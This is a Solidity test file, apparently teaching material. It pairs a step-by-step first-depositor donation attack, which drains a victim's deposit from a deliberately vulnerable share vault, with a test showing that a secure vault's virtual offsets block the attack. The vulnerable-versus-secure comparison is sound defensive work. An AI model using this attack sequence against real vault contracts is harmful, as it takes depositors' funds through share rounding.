// SPDX-License-Identifier: MIT
pragma solidity ^0.8.25;

import {Test} from "forge-std/Test.sol";
import {
    VulnerableShareVault
} from "../../src/arithmetic-precision/VulnerableShareVault.sol";
import {
    SecureShareVault
} from "../../src/arithmetic-precision/SecureShareVault.sol";

contract ShareVaultInflationTest is Test {
    VulnerableShareVault vault;

    address attacker = makeAddr("attacker");
    address victim = makeAddr("victim");

    function setUp() public {
        vault = new VulnerableShareVault();

        vm.deal(attacker, 2 ether);
        vm.deal(victim, 1 ether);
    }

    function test_DonationAttackStealsVictimDeposit() public {
        uint256 attackerInitialBalance = attacker.balance;

        // 1. Attacker becomes the first shareholder with 1 wei.
        vm.prank(attacker);
        vault.deposit{value: 1 wei}();

        assertEq(vault.shares(attacker), 1);
        assertEq(vault.totalShares(), 1);

        // 2. Attacker donates 1 ETH directly to the vault.
        // No additional shares are minted.
        vm.prank(attacker);
        (bool success, ) = address(vault).call{value: 1 ether}("");
        assertTrue(success);

        // 3. Victim deposits 1 ETH.
        vm.prank(victim);
        vault.deposit{value: 1 ether}();

        // 4. Victim receives zero shares due to integer rounding.
        assertEq(vault.shares(victim), 0);
        assertEq(vault.totalShares(), 1);

        // 5. Attacker redeems their single share.
        vm.prank(attacker);
        vault.redeem(1);

        // 6. Attacker captures the victim's deposit.
        assertEq(attacker.balance, attackerInitialBalance + 1 ether);
        assertEq(address(vault).balance, 0);
        assertEq(vault.shares(victim), 0);
    }

    function test_VirtualOffsetsPreventZeroShareAttack() public {
        SecureShareVault secureVault = new SecureShareVault();

        // Attacker deposits 1 wei.
        vm.prank(attacker);
        secureVault.deposit{value: 1 wei}();

        // Attacker donates 1 ETH directly.
        vm.prank(attacker);
        (bool success, ) = address(secureVault).call{value: 1 ether}("");
        assertTrue(success);

        // Victim deposits 1 ETH.
        vm.prank(victim);
        uint256 victimShares = secureVault.deposit{value: 1 ether}();

        // Virtual offsets prevent the victim from receiving zero shares.
        assertGt(victimShares, 0);
        assertEq(secureVault.shares(victim), victimShares);

        // Attacker redeems their share.
        vm.prank(attacker);
        uint256 attackerAssets = secureVault.redeem(1);

        // Attacker receives less than the 1 ETH donation.
        assertEq(attackerAssets, 666666666666666667);

        // Attacker's final balance is lower than their initial 2 ETH.
        assertLt(attacker.balance, 2 ether);

        // Victim can still redeem their share.
        vm.prank(victim);
        uint256 victimAssets = secureVault.redeem(victimShares);

        assertEq(victimAssets, 666666666666666667);

        // All real shares have been redeemed.
        assertEq(secureVault.totalShares(), 0);

        // ETH remains associated with the virtual share.
        assertEq(address(secureVault).balance, 666666666666666667);
    }
}
